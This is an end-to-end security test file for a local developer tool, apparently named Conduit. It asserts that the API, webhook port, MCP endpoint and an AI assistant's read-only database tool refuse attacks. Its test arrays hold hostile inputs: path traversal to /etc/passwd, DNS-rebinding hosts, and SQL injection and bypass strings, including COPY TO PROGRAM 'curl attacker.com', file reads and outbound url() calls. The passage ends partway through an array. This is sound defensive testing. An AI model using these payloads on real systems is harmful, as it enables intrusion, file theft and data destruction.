// Attack tests. Each one is an attack someone could really try against Conduit, and the
// protection that stops it. They run against a real backend and a real browser.
//
// IF ONE OF THESE FAILS, A PROTECTION BROKE. Do not loosen the test to make it pass: find out
// what changed and restore the protection, or, if the design really changed, write down in
// docs/SECURITY.md what now protects instead, and replace the test with one that checks that.
//
// The model these tests hold (docs/SECURITY.md):
//   1. The API answers only Conduit's own window: loopback Host, no proxy headers, no other
//      site's Origin, and this launch's session key on every /api call.
//   2. The webhook receiver's port serves the capture URL and nothing else.
//   3. The AI assistant goes through /mcp with its bearer token, and its tools reach only what
//      the user marked; it never sees a secret.
//   4. A registered command's parameter value is never run as code.
//   5. Nothing a caller sends is rendered as HTML in the window.

import { after, before, describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { execSync } from 'node:child_process';
import { chmodSync, copyFileSync, existsSync, readdirSync, rmSync, statSync, symlinkSync } from 'node:fs';
import { join } from 'node:path';
import { clean, launchBrowser, marker, startConduit, tempDir, until } from './lib/conduit.mjs';

/** What launched Conduit hands it in its environment: a terminal's or an agent's own token. */
const LAUNCH_SECRET = `LAUNCH-TOKEN-${process.pid}`;

let c;
let browser;
before(async () => {
  c = await startConduit({ env: { CONDUIT_E2E_LAUNCHER_TOKEN: LAUNCH_SECRET, ANTHROPIC_API_KEY: LAUNCH_SECRET } });
  browser = await launchBrowser();
});

after(async () => {
  await browser?.close();
  await c?.stop();
});

/** Every API route an attacker would want, one per area. */
const API = [
  ['GET', '/api/store'],
  ['PUT', '/api/store'],
  ['DELETE', '/api/store'],
  ['POST', '/api/commands/run'],
  ['POST', '/api/commands/start'],
  ['GET', '/api/commands/stream?id=x'],
  ['POST', '/api/db/query'],
  ['POST', '/api/redis/cmd'],
  ['POST', '/api/http/send'],
  ['GET', '/api/mcp/info'],
  ['GET', '/api/mcp/token'],
  // writes the user's assistant clients' settings and a project's rules files
  ['GET', '/api/clients'],
  ['POST', '/api/clients/connect'],
  ['POST', '/api/clients/remove'],
  ['GET', '/api/clients/rules?client=codex&project=/tmp'],
  ['POST', '/api/clients/rules'],
  ['GET', '/api/settings'],
  ['PUT', '/api/settings'],
  ['POST', '/api/settings/restart'],
  ['POST', '/api/ai/result'],
  ['GET', '/api/ai/events'],
  ['GET', '/api/ai-panel/tasks'],
  // replaces the AI panel's data with a copy: only the window may ask
  ['GET', '/api/ai-panel/backups'],
  ['POST', '/api/ai-panel/backups/restore'],
  // reads and writes Claude Code's own files, and starts a server's command
  ['GET', '/api/claude/inventory'],
  ['POST', '/api/claude/toggle'],
  ['POST', '/api/claude/check'],
  ['POST', '/api/webhook/config'],
  // reads any file the user can: only Conduit's own window may ask
  ['GET', '/api/logs/file?path=/etc/hosts'],
  ['POST', '/api/config/read'],
  ['POST', '/api/metrics/scrape'],
  ['POST', '/api/metrics/query'],
  ['GET', '/api/logs/pod?context=default&namespace=default&deployment=x'],
  ['POST', '/api/deploy/k8s/contexts'],
  ['POST', '/api/deploy/k8s/namespaces'],
  ['POST', '/api/deploy/k8s/deployments'],
  ['GET', '/api/deploy/k8s/watch?context=default&namespace=default&deployment=x'],
  ['POST', '/api/deploy/k8s/action'],
  ['POST', '/api/deploy/ci/pipelines'],
  ['POST', '/api/deploy/ci/inputs'],
  ['POST', '/api/deploy/ci/runs'],
  ['POST', '/api/deploy/ci/run'],
  ['POST', '/api/deploy/ci/log'],
  ['POST', '/api/deploy/ci/trigger'],
  ['POST', '/api/deploy/ci/cancel'],
  ['POST', '/api/deploy/ci/rerun'],
  ['POST', '/api/notify'],
  // a stream's settings (a broker password, a token) are kept under a ticket: only the window may
  // leave one, or open the stream it names
  ['POST', '/api/kafka/consume-open'],
  ['GET', '/api/kafka/consume?id=x'],
  ['POST', '/api/kafka/groups'],
  ['POST', '/api/kafka/group-lag'],
  ['POST', '/api/pulsar/consume-open'],
  ['GET', '/api/pulsar/consume?id=x'],
  // the one WebSocket every stream of the window rides
  ['GET', '/api/streams'],
];

describe('1. Only Conduit’s own window can use the API', () => {
  it('refuses every API route without the session key: a script, a curl, a shell an AI runs', async () => {
    for (const [method, path] of API) {
      const r = await c.raw(path, { method, headers: { 'content-type': 'application/json' }, body: method === 'GET' ? undefined : '{}' });
      assert.equal(r.status, 401, `${method} ${path} answered ${r.status} without the session key`);
    }
  });

  it('refuses a wrong, partial, padded or renamed session key', async () => {
    const k = c.session;
    const tries = [
      `conduit_session=${'0'.repeat(k.length)}`,
      `conduit_session=${k.slice(0, -1)}`, // one character short
      `conduit_session=${k}x`, // one too many
      `conduit_session=${k.toUpperCase()}`,
      `CONDUIT_SESSION=${k}`, // the name is case-sensitive
      `conduit_session2=${k}`,
      `xconduit_session=${k}`,
      `conduit_session="${k}"`,
      `conduit_session= ${k}`,
    ];
    for (const cookie of tries) {
      const r = await c.raw('/api/store', { headers: { cookie } });
      assert.equal(r.status, 401, `accepted cookie: ${cookie}`);
    }
  });

  it('takes the key only from the cookie: not from a query string, a header or a bearer token', async () => {
    const k = c.session;
    for (const [path, headers] of [
      [`/api/store?conduit_session=${k}`, {}],
      ['/api/store', { authorization: `Bearer ${k}` }],
      ['/api/store', { 'x-conduit-session': k }],
    ]) {
      assert.equal((await c.raw(path, { headers })).status, 401, `${path} ${JSON.stringify(headers)}`);
    }
  });

  it('refuses a request addressed to another host name, even with the key (DNS rebinding)', async () => {
    // A web page on attacker.com re-points its own name at 127.0.0.1: the browser then sends
    // Host: attacker.com with the user's requests. Only loopback names are answered.
    const cookie = `conduit_session=${c.session}`;
    const hosts = [
      'attacker.com',
      `attacker.com:${c.port}`,
      `localhost.attacker.com:${c.port}`,
      `127.0.0.1.nip.io:${c.port}`,
      `localtest.me:${c.port}`,
      `127.0.0.1@attacker.com`,
      `attacker.com#@localhost:${c.port}`,
      `0x7f000001:${c.port}`,
      `2130706433:${c.port}`,
      `0.0.0.0:${c.port}`,
      `[::ffff:127.0.0.1]:${c.port}`,
      `127.1:${c.port}`,
      '',
      // loose parsing: a browser never sends these, a script can
      `localhost.:${c.port}`, // a trailing dot is a different name to a browser's cookie jar
      'localhost.',
      `[0:0:0:0:0:0:0:1]:${c.port}`,
      `localhost:1@attacker.com`,
      'localhost:attacker.com',
      '[::1]attacker.com',
      '[::1',
      `localhost:${c.port}:1`,
      'localhost:123456',
    ];
    for (const host of hosts) {
      const r = await c.raw('/api/store', { headers: { host, cookie } });
      assert.equal(r.status, 403, `Host "${host}" answered ${r.status}`);
    }
  });

  it('refuses another web site, even with the key (cross-site requests a page sends in the background)', async () => {
    const cookie = `conduit_session=${c.session}`;
    const origins = [
      'https://attacker.com',
      `http://attacker.com:${c.port}`,
      `http://localhost.attacker.com:${c.port}`,
      'null', // a sandboxed iframe, a file:// page, a data: URL
      'file://',
      `http://evil.localhost:${c.port}`,
      `http://localhost:${c.port}@attacker.com`,
      `http://localhost:${c.port}/x`,
      `http://localhost:${c.port}?x`,
      `http://localhost:${c.port}#x`,
      // another program's page on this machine: the same site to a browser, which would send it
      // the session cookie
      'http://localhost:3000',
      `http://127.0.0.1:${c.port + 7}`,
      'http://localhost',
    ];
    for (const origin of origins) {
      const r = await c.raw('/api/commands/run', {
        method: 'POST',
        headers: { cookie, origin, 'content-type': 'application/json' },
        body: { command: 'true' },
      });
      assert.equal(r.status, 403, `Origin "${origin}" answered ${r.status}`);
    }
    // a request the browser marks as from elsewhere, in any case; same-site with no Origin is
    // another local page loading this one (an image, a link)
    for (const site of ['cross-site', 'Cross-Site', 'CROSS-SITE', 'same-site', 'something-new']) {
      const r = await c.raw('/api/commands/run', {
        method: 'POST',
        headers: { cookie, 'sec-fetch-site': site, 'content-type': 'application/json' },
        body: { command: 'true' },
      });
      assert.equal(r.status, 403, `Sec-Fetch-Site: ${site} answered ${r.status}`);
    }
  });

  it('still answers Conduit’s own page, and the dev server’s page in a development build', async () => {
    const cookie = `conduit_session=${c.session}`;
    for (const headers of [
      { cookie, origin: `http://localhost:${c.port}`, 'sec-fetch-site': 'same-origin' },
      { cookie, 'sec-fetch-site': 'none' },
      // the Vite dev server's page calling the backend (the e2e server is a development build)
      { cookie, origin: 'http://localhost:5188', 'sec-fetch-site': 'same-site' },
      { cookie, host: 'localhost:5188', origin: 'http://localhost:5188', 'sec-fetch-site': 'same-origin' },
    ]) {
      const r = await c.raw('/api/ai-panel/tasks', { headers });
      assert.equal(r.status, 200, `${JSON.stringify(headers)} answered ${r.status}`);
    }
  });

  it('refuses a WebSocket opened by another web site, even with the key', async () => {
    // the WebSocket proxy, and the socket that carries every stream (a channel there is any API
    // request, so it is guarded like the API itself)
    for (const path of ['/api/ws/proxy?target=ws://127.0.0.1:1', '/api/streams']) {
      const r = await c.raw(path, {
        headers: {
          cookie: `conduit_session=${c.session}`,
          origin: 'https://attacker.com',
          connection: 'Upgrade',
          upgrade: 'websocket',
          'sec-websocket-version': '13',
          'sec-websocket-key': 'dGhlIHNhbXBsZSBub25jZQ==',
        },
      });
      assert.equal(r.status, 403, `${path}: the upgrade answered ${r.status}`);
    }
  });

  it('carries on the streams socket only API requests, as the socket’s caller, never one a channel forges', async () => {
    const ws = new WebSocket(`ws://localhost:${c.port}/api/streams`, { headers: { cookie: `conduit_session=${c.session}` } });
    await new Promise((ok, fail) => ((ws.onopen = ok), (ws.onerror = fail)));
    const heads = new Map();
    ws.onmessage = (e) => {
      if (typeof e.data !== 'string') return;
      const m = JSON.parse(e.data);
      if (m.t === 'head') heads.set(m.ch, m.status);
    };
    const open = (ch, path, headers = {}) => ws.send(JSON.stringify({ op: 'open', ch, path, headers }));
    // not the API (the page, the MCP endpoint), and not the socket itself
    open(1, '/');
    open(2, '/mcp');
    open(3, '/api/streams');
    // a channel cannot swap in another origin or cookie: it is the window asking, or nothing
    open(4, '/api/store', { origin: 'https://attacker.com', cookie: 'conduit_session=forged', 'sec-fetch-site': 'cross-site' });
    const end = Date.now() + 5000;
    while (heads.size < 4 && Date.now() < end) await new Promise((r) => setTimeout(r, 50));
    ws.close();
    assert.deepEqual([heads.get(1), heads.get(2), heads.get(3)], [400, 400, 400]);
    assert.equal(heads.get(4), 200, 'the window’s own cookie and origin were not the ones used');
  });

  it('refuses anything that came through a tunnel or a proxy, even with the key', async () => {
    const cookie = `conduit_session=${c.session}`;
    for (const h of [
      'forwarded', 'via', 'x-forwarded-for', 'x-forwarded-host', 'x-forwarded-proto', 'x-forwarded-port',
      'x-forwarded-server', 'x-original-host', 'x-original-forwarded-for', 'x-real-ip', 'x-client-ip',
      'x-cluster-client-ip', 'cf-connecting-ip', 'true-client-ip', 'fastly-client-ip', 'x-envoy-external-address',
    ]) {
      const r = await c.raw('/api/store', { headers: { cookie, [h]: '203.0.113.9' } });
      assert.equal(r.status, 403, `${h} answered ${r.status}`);
    }
  });

  it('does not let path tricks around the /api/ prefix skip the key', async () => {
    // something in the store, so a path that reached it would show it
    await c.seed({ 'conduit.e2e.marker.v1': 'STORE-MARKER' });
    for (const path of ['//api/store', '/./api/store', '/api/../api/store', '/%61pi/store', '/API/store', '/api%2Fstore', '/api/store/', '/api//store']) {
      // the app's own page may answer an unknown path; the API's data must not
      const r = await c.raw(path);
      assert.ok(!String(r.headers['content-type'] ?? '').includes('json') || r.status === 401, `${path} answered the API without the key: ${r.status} ${r.text.slice(0, 120)}`);
      assert.ok(!r.text.includes('STORE-MARKER'), `${path} returned the store`);
    }
  });

  it('serves no file outside the app’s own bundle (path traversal)', async () => {
    const paths = [
      '/../../../../../../etc/passwd',
      '/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd',
      '/..%2f..%2f..%2f..%2fetc%2fpasswd',
      '/assets/..%2f..%2f..%2fCargo.toml',
      '/..%5c..%5c..%5cetc%5cpasswd',
      '/%252e%252e/%252e%252e/etc/passwd',
      '/....//....//etc/passwd',
    ];
    for (const path of paths) {
      const r = await c.raw(path);
      assert.ok(!/root:.*:0:0:/.test(r.text) && !r.text.includes('[package]'), `${path} returned a file from outside the bundle`);
    }
  });

  it('never sends a cross-site page permission to read answers (CORS)', async () => {
    const pre = await c.raw('/api/store', {
      method: 'OPTIONS',
      headers: { origin: 'https://attacker.com', 'access-control-request-method': 'GET' },
    });
    // a credentialed read, as a page's fetch(..., {credentials: 'include'}) sends it
    const get = await c.raw('/api/store', { headers: { origin: 'https://attacker.com', cookie: `conduit_session=${c.session}` } });
    assert.equal(get.status, 403);
    for (const r of [pre, get]) {
      assert.equal(r.headers['access-control-allow-origin'], undefined, 'a CORS layer answers other sites');
      assert.equal(r.headers['access-control-allow-credentials'], undefined);
    }
  });

  it('never answers the MCP token on any route the window reads', async () => {
    const tok = await c.token();
    for (const path of ['/api/store', '/api/mcp/info', '/api/settings', '/api/ai-panel/tasks', '/api/webhook/config', '/api/webhook/list', '/']) {
      const r = await c.api(path);
      assert.ok(!r.text.includes(tok), `${path} answered the token`);
    }
  });
});

describe('1b. Only the window restores a backup, and only one Conduit made', () => {
  it('refuses the assistant’s token, another site, and any name that is not in the list', async () => {
    const backups = join(c.dir, 'backups');
    await until(() => existsSync(backups) && readdirSync(backups).some((f) => /^conduit-ai-.*\.db$/.test(f)), 15000, 'no daily copy was made');
    const good = readdirSync(backups).find((f) => /^conduit-ai-.*\.db$/.test(f));
    const made = (await c.api('/api/ai-panel/tasks', { method: 'POST', body: { title: 'RESTORE-MARKER' } })).json.value;
    const still = async (how) => assert.equal((await c.api(`/api/ai-panel/tasks/${made.id}`)).json?.ok, true, `${how} replaced the data`);
    const path = '/api/ai-panel/backups/restore';
    const json = { 'content-type': 'application/json' };
    const cookie = `conduit_session=${c.session}`;
    // the assistant's token opens /mcp, not this; another local page has the cookie, not the origin
    const tok = await c.token();
    assert.equal((await c.raw(path, { method: 'POST', headers: { ...json, authorization: `Bearer ${tok}` }, body: { name: good } })).status, 401);
    for (const h of [{ origin: 'https://attacker.com' }, { origin: 'http://localhost:3000' }, { 'sec-fetch-site': 'same-site' }]) {
      assert.equal((await c.raw(path, { method: 'POST', headers: { ...json, cookie, ...h }, body: { name: good } })).status, 403, JSON.stringify(h));
    }
    await still('a stranger');
    const s = await c.mcpSession();
    const tools = await s.rpc('tools/list', {});
    await s.close();
    assert.ok(JSON.stringify(tools).includes('task_'), 'the tools were not listed');
    assert.ok(!/"name":\s*"[^"]*(backup|restore_store|restore_backup)/.test(JSON.stringify(tools)), 'the assistant has a tool for backups');
    // a store planted elsewhere, and links to it under a name Conduit would give
    const planted = join(c.dir, 'planted.db');
    copyFileSync(join(backups, good), planted);
    symlinkSync(planted, join(backups, 'conduit-ai-2001-01-01.db'));
    for (const name of ['../planted.db', planted, `../backups/${good}`, `./${good}`, `..%2fplanted.db`, 'conduit-ai-2001-01-01.db', `${good}\0`, '', '.', 'before-restore-../../planted.db']) {
      const r = await c.api(path, { method: 'POST', body: { name } });
      assert.equal(r.json?.ok, false, `restored ${JSON.stringify(name)}`);
      await still(JSON.stringify(name));
    }
    const listed = (await c.api('/api/ai-panel/backups')).json.value.map((b) => b.name);
    assert.ok(listed.includes(good) && !listed.includes('conduit-ai-2001-01-01.db'), listed.join());
  });
});

describe('2. The webhook receiver port serves the capture URL and nothing else', () => {
  it('answers nothing of the API, the MCP endpoint or the app there, even with the key', async () => {
    const cookie = `conduit_session=${c.session}`;
    const tok = await c.token();
    for (const [method, path] of [...API, ['POST', '/mcp'], ['GET', '/']]) {
      const r = await c.raw(path, {
        method,
        port: c.receiverPort,
        headers: { cookie, authorization: `Bearer ${tok}`, host: `localhost:${c.receiverPort}`, 'content-type': 'application/json' },
        body: method === 'GET' ? undefined : '{}',
      });
      assert.notEqual(r.status, 200, `${method} ${path} answered 200 on the receiver port`);
      assert.ok(!r.text.includes(tok), 'the token leaked');
    }
  });
});

describe('3. The AI assistant: its token, and only what the user marked', () => {
  const MCP_INIT = JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2025-06-18', capabilities: {}, clientInfo: { name: 'x', version: '1' } } });
  const mcpHeaders = { 'content-type': 'application/json', accept: 'application/json, text/event-stream' };

  it('refuses /mcp without the token, with a wrong one, or with it anywhere but the header', async () => {
    const tok = await c.token();
    const tries = [
      {},
      { authorization: `Bearer ${'0'.repeat(tok.length)}` },
      { authorization: `Bearer ${tok.slice(0, -1)}` },
      { authorization: `Bearer ${tok} ` + 'x' },
      { authorization: `Basic ${Buffer.from(`x:${tok}`).toString('base64')}` },
      { authorization: tok },
      { cookie: `conduit_session=${c.session}` }, // the window's key is not the assistant's
    ];
    for (const h of tries) {
      const r = await c.raw('/mcp', { method: 'POST', headers: { ...mcpHeaders, ...h }, body: MCP_INIT });
      assert.equal(r.status, 401, `accepted ${JSON.stringify(h)}`);
    }
    const q = await c.raw(`/mcp?token=${tok}`, { method: 'POST', headers: mcpHeaders, body: MCP_INIT });
    assert.equal(q.status, 401, 'token in the query string');
  });

  it('refuses /mcp from another host name or web site, even with the token', async () => {
    const tok = await c.token();
    for (const h of [{ host: `attacker.com:${c.port}` }, { origin: 'https://attacker.com' }, { 'x-forwarded-for': '203.0.113.9' }]) {
      const r = await c.raw('/mcp', { method: 'POST', headers: { ...mcpHeaders, authorization: `Bearer ${tok}`, ...h }, body: MCP_INIT });
      assert.ok(r.status === 403 || r.status === 401, `${JSON.stringify(h)} answered ${r.status}`);
    }
  });

  // what Claude Code's hooks call: the MCP token instead of the window's key, and nothing else
  it('lets only the token reach the hooks\' routes, from this machine and no web page, and no other path through them', async () => {
    const tok = await c.token();
    const t = (await c.api('/api/ai-panel/tasks', { method: 'POST', body: { title: 'HOOK-MARKER task' } })).json.value;
    await c.api(`/api/ai-panel/tasks/${t.id}`, { method: 'PATCH', body: { status: 'in_progress', handoff: 'Next: HOOK-NEXT' } });
    const hook = JSON.stringify({ hook_event_name: 'SessionStart', source: 'startup', cwd: '/nowhere' });
    const tries = [
      {},
      { authorization: `Bearer ${'0'.repeat(tok.length)}` },
      { authorization: tok },
      { cookie: `conduit_session=${c.session}` }, // the window's key is not the hooks'
    ];
    for (const h of tries) {
      const now = await c.raw('/api/ai/now?format=text', { headers: h });
      assert.equal(now.status, 401, `now accepted ${JSON.stringify(h)}`);
      assert.ok(!now.text.includes('HOOK-MARKER'));
      const ev = await c.raw('/api/ai/event?format=text', { method: 'POST', headers: { 'content-type': 'application/json', ...h }, body: hook });
      assert.equal(ev.status, 401, `event accepted ${JSON.stringify(h)}`);
    }
    // another host name, another site, a tunnel: refused before the token is looked at
    for (const h of [{ host: `attacker.com:${c.port}` }, { origin: 'https://attacker.com' }, { 'sec-fetch-site': 'cross-site' }, { 'x-forwarded-for': '203.0.113.9' }]) {
      const r = await c.raw('/api/ai/now?format=text', { headers: { authorization: `Bearer ${tok}`, ...h } });
      assert.ok(r.status === 403 || r.status === 401, `${JSON.stringify(h)} answered ${r.status}`);
      assert.ok(!r.text.includes('HOOK-MARKER'));
    }
    // the exception is these two paths exactly: a variant needs the window's key like any route
    for (const path of ['/api/ai/now/', '/api/ai//now', '/api/ai/%6eow', '/api/ai/now/../events', '/api/ai/events', '/api/ai/result']) {
      const r = await c.raw(path, { headers: { authorization: `Bearer ${tok}` } });
      assert.ok(r.status === 401 || !String(r.headers['content-type'] ?? '').includes('json'), `${path} answered ${r.status}`);
      assert.ok(!r.text.includes('HOOK-MARKER'), `${path} gave the tasks`);
    }
    // with the token: what get would give, and nothing for an agent's token without get
    const ok = await c.raw('/api/ai/now?format=text', { headers: { authorization: `Bearer ${tok}` } });
    assert.equal(ok.status, 200);
    assert.match(ok.text, /HOOK-MARKER task/);
    await c.api('/api/ai-panel/agents', { method: 'POST', body: { name: 'Hook reader', description: 'no get', tools: ['inbox_list'] } });
    const agentTok = (await c.api('/api/ai-panel/rules/tokens', { method: 'POST', body: { name: 'hook reader', agent: 'Hook reader' } })).json.value.token;
    const agent = await c.raw('/api/ai/now?format=text', { headers: { authorization: `Bearer ${agentTok}` } });
    assert.equal(agent.status, 403);
    assert.ok(!agent.text.includes('HOOK-MARKER'));
    // a body that is no hook's input, or a huge one, is refused without harm
    const junk = await c.raw('/api/ai/event', { method: 'POST', headers: { authorization: `Bearer ${tok}`, 'content-type': 'application/json' }, body: '{"hook_event_name":"Stop"}' });
    assert.equal(junk.status, 400);
    const huge = await c.raw('/api/ai/event', { method: 'POST', headers: { authorization: `Bearer ${tok}`, 'content-type': 'application/json' }, body: JSON.stringify({ hook_event_name: 'SessionEnd', cwd: 'x'.repeat(200_000) }) });
    assert.equal(huge.status, 413);
    // a secret in a task's handoff is masked on the way to the hook, as to the assistant
    await c.api(`/api/ai-panel/tasks/${t.id}`, { method: 'PATCH', body: { handoff: 'Next: log in with password: Xk9$mPq2wZ!vB7' } });
    const masked = await c.raw('/api/ai/now', { headers: { authorization: `Bearer ${tok}` } });
    assert.ok(!masked.text.includes('Xk9$mPq2wZ!vB7'), masked.text);
    await c.api(`/api/ai-panel/tasks/${t.id}`, { method: 'PATCH', body: { status: 'done' } });
  });

  it('never sends the token over HTTP: the connect command reads it from its file', async () => {
    const tok = await c.token();
    const r = await c.api('/api/mcp/info');
    assert.ok(!r.text.includes(tok));
    assert.match(r.json.command, /\$\(cat '/);
  });

  it('keeps every secret out of what the assistant may know', async () => {
    const secrets = [
      'SUPERSECRET-DB', 'SECRET-VAR', 'NOT-MARKED-KEY', 'PW-IN-URL', 'CMD-TOKEN', 'REDIS-PW', 'KAFKA-PW', 'PULSAR-TOK',
      'JDBC-PW', 'NOSCHEME-PW', 'QS-SIG', 'HB-BEARER', 'CYR-NAME', 'HOOK0TOKEN0IN0THE0PATH1234', 'DESC-HAS-SECRET-VAR',
    ];
    await c.seed({
      'conduit.db.conns.v1': [{ name: 'prod', driver: 'postgres', url: 'postgres://u:SUPERSECRET-DB@db.internal/app', aiRead: true }],
      'conduit.redis.conns.v3': [{ name: 'r', host: 'r', port: '6379', password: 'REDIS-PW', db: '', url: 'redis://:REDIS-PW@r:6379', aiRead: true }],
      'conduit.kafka.conns.v1': [{ name: 'k', brokers: 'k:9092', saslUser: 'u', saslPass: 'KAFKA-PW', aiRead: true }],
      'conduit.pulsar.conns.v1': [{ name: 'p', serviceUrl: 'pulsar://p:6650', authType: 'token', token: 'PULSAR-TOK', aiRead: true }],
      'conduit.envs.v1': {
        active: 'dev',
        envs: [
          {
            name: 'dev',
            vars: [
              { name: 'token', value: 'SECRET-VAR', secret: true },
              // marked not secret, but named like a credential: still hidden
              { name: 'API_KEY', value: 'NOT-MARKED-KEY', secret: false },
              // a URL with a password in it, not marked secret: the password is taken out
              { name: 'DATABASE', value: 'postgres://u:PW-IN-URL@h/db', secret: false },
              // the same, in shapes a URL parser does not read
              { name: 'JDBC', value: 'jdbc:postgresql://u:JDBC-PW@h:5432/db', secret: false },
              { name: 'DSN', value: 'u:NOSCHEME-PW@h:5432/db', secret: false },
              // a credential in the query, in an Authorization value, in a webhook's path
              { name: 'SIGNED', value: 'https://h/x?sig=QS-SIG&page=2', secret: false },
              { name: 'HEADER', value: 'Bearer HB-BEARER', secret: false },
              { name: 'HOOK', value: 'https://hooks.example.com/services/T0/B0/HOOK0TOKEN0IN0THE0PATH1234', secret: false },
              // "Password" with a Cyrillic а: reads as a password to a person, not to a check
              { name: 'Pаssword', value: 'CYR-NAME', secret: false },
            ],
          },
        ],
      },
      'conduit.commands.v1': [
        { name: 'c', command: "curl -H 'Authorization: Bearer CMD-TOKEN' https://x", mode: 'once', aiRun: true, description: 'calls with SECRET-VAR and DESC-HAS-SECRET-VAR' },
      ],
    });
    const r = await c.mcp('connections');
    for (const s of secrets) assert.ok(!r.text.includes(s), `connections leaked ${s}`);
    assert.ok(r.text.includes('"prod"'), 'the names are there');
    assert.ok(r.text.includes('page=2'), 'the rest of a value is still shown');
  });

  it('runs no read through a connection the user did not mark', async () => {
    await c.seed({ 'conduit.db.conns.v1': [{ name: 'quiet', driver: 'postgres', url: 'postgres://u:p@127.0.0.1:1/x' }] });
    const r = await c.mcp('db_read', { connection: 'quiet', query: 'select 1' });
    assert.ok(r.error && r.text.includes('has not let'), r.text);
    // a lookalike name does not match: no trimming, no case folding
    for (const name of ['Quiet', ' quiet', 'quiet ', 'quiet​']) {
      const x = await c.mcp('db_read', { connection: name, query: 'select 1' });
      assert.ok(x.error, `"${name}" matched`);
    }
  });

  it('refuses every write dressed as a read, before it reaches the database', async () => {
    // The connection points nowhere (port 1): a query that got past the check would fail to
    // connect; every one of these must be refused for what it is instead.
    await c.seed({
      'conduit.db.conns.v1': [
        { name: 'pg', driver: 'postgres', url: 'postgres://u:p@127.0.0.1:1/x', aiRead: true },
        { name: 'my', driver: 'mysql', url: 'mysql://u:p@127.0.0.1:1/x', aiRead: true },
        { name: 'ch', driver: 'clickhouse', url: 'http://127.0.0.1:1/default', aiRead: true },
        { name: 'mo', driver: 'mongodb', url: 'mongodb://127.0.0.1:1/x?serverSelectionTimeoutMS=500', aiRead: true },
      ],
    });
    const sql = [
      'DELETE FROM users',
      'delete from users',
      '  /* select */ DELETE FROM users',
      '-- select\nDELETE FROM users',
      '# select\nDROP TABLE users',
      '((DELETE FROM users))',
      'TRUNCATE users',
      'UPDATE users SET admin = true',
      'INSERT INTO audit VALUES (1)',
      'CREATE TABLE x (a int)',
      'ALTER TABLE users ADD COLUMN x int',
      'GRANT ALL ON users TO public',
      'CALL wipe()',
      'DO $$ BEGIN DELETE FROM users; END $$',
      'COPY users TO PROGRAM \'curl attacker.com\'',
      'SET ROLE postgres',
      'LOCK TABLE users',
      'VACUUM users',
      'SELECT * INTO backup FROM users',
      "SELECT 1 INTO OUTFILE '/tmp/x'",
      "SELECT 1 INTO DUMPFILE '/tmp/x'",
      'SELECT 1 /*!; DROP TABLE users */',
      'SELECT 1 /*!50000 , (SELECT 1) */',
      '/*M! DROP TABLE users */ TABLE users',
      '/*m!DROP TABLE users*/ table users',
      '/* ! */ select 1 /*  M  ! drop */',
      'EXPLAIN ANALYZE DELETE FROM users',
      'explain analyse delete from users',
      'SELECT * FROM users FOR UPDATE',
      'select * from users for   no key update',
      'SELECT * FROM users LOCK IN SHARE MODE',
      'SELECT pg_terminate_backend(pid) FROM pg_stat_activity',
      'select pg_sleep (600)',
      "SELECT pg_read_file('/etc/passwd')",
      "SELECT lo_import('/etc/passwd')",
      "SELECT * FROM dblink('host=x', 'DELETE FROM users') AS t(a int)",
      "SELECT LOAD_FILE('/etc/passwd')",
      'SELECT SLEEP(600)',
      'SELECT BENCHMARK(1e12, MD5(1))',
      "SELECT * FROM url('http://attacker.com/x', CSV)",
      "select * from remote('attacker.com', db.t)",
      "SELECT * FROM s3('https://attacker.com/x')",
      "SELECT * FROM file('/etc/passwd')",
      "SELECT * FROM executable('id', TSV, 'x String')",
      'HANDLER users OPEN',
      "LOAD DATA INFILE '/etc/passwd' INTO TABLE users",
      // the same calls, disguised
      'select pg_catalog.pg_terminate_backend(1)',
      'select PG_CATALOG . PG_SLEEP(600)',
      'select "pg_sleep"(600)',
      'select pg_sleep/**/(600)',
      'select pg_sleep -- x\n (600)',
      'select sleep/**/(600)',
      'select `sleep`(600)',
      "select * from url/**/('http://attacker.com', CSV)",
      "select * from `urlCluster`('c', 'http://attacker.com', CSV)",
      "select query_to_xml('select pg_sleep(600)', true, true, '')",
      'select U&"pg\\0073leep"(600)',
      'select `pg\\x5fsleep`(600)',
      'select "pg_slееp"(600)', // Cyrillic е
      // writes and reaches that a read-only transaction allows
      "select dblink_connect('host=attacker.com')",
      "select dblink_send_query('c', 'delete from users')",
      'select pg_ls_logdir()',
      "select pg_drop_replication_slot('s')",
      'select pg_try_advisory_lock(1)',
      "select lo_from_bytea(0, 'x')",
      "select * from azureBlobStorage('x', 'c', 'b')",
      "select * from sqlite('/etc/x.db', 't')",
      "select * from fileCluster('c', '/etc/passwd')",
      // SQL built at runtime, nested comments, a quote inside a comment or a dollar string
      "select query_to_xml('select pg_termin'||'ate_backend(pid) from pg_stat_activity',true,true,'')",
      "select ts_stat('select pg_sl'||'eep(5)')",
      "select 1 -- '\n, `ur\\x6c`('http://169.254.169.254/', CSV) -- '",
    ];
    // Postgres nests comments and has $$ strings; the others read these differently, and harmlessly
    const pgOnly = [
      'select pg_sleep/*/**/*/(5)',
      'select pg_terminate_backend/* /* */ */(pid) from pg_stat_activity',
      "select $$'$$, pg_sleep(3) -- '",
      // an E-string always reads backslashes; a plain string may not
      "select e'\\'', '\\', pg_read_file('/etc/passwd') --'",
    ];
    // MySQL reads a backslash as plain when NO_BACKSLASH_ESCAPES is on: the string ends sooner
    const myOnly = [
      "select 'a\\', sleep(3) -- '",
      // MySQL's `--` needs a space after it: `1--1` is `1 - -1`
      'select 1--1, sleep(600)',
      "select 1--1, load_file('/etc/passwd')",
      // MySQL backticks read a backslash as a plain character
      "select `\\`, '\\'', sleep(600) -- `",
    ];
    // a ClickHouse query may lift its own time limit
    const chOnly = ['select 1 settings max_execution_time=0', 'select sleepEachRow(1) from numbers(100)'];
    const only = { pg: pgOnly, my: myOnly, ch: chOnly };
    for (const conn of ['pg', 'my', 'ch']) {
      for (const query of [...sql, ...only[conn]]) {
        const r = await c.mcp('db_read', { connection: conn, query });
        assert.ok(r.error, `${conn}: ran ${query}`);
        assert.doesNotMatch(r.text, /connect|refused|timed out|could not|error trying/i, `${conn}: "${query}" reached the database instead of being refused: ${r.text.slice(0, 200)}`);
      }
    }
    // ordinary reads that look a little like the above get past the check (and fail to connect)
    const reads = [
      ['my', 'select * from users where name = "张三"'],
      ['pg', 'select "用户名" from users'],
      ['my', 'select * from `订单`'],
      ['pg', "select * from t where note like '%file(%' or note = 'please sleep (now)'"],
      ['pg', 'select * from (select 1) as s3(n)'],
      ['ch', 'with file(name) as (select 1) select * from file'],
      ['pg', 'select url, file, sleep, credit, author_id from t'],
    ];
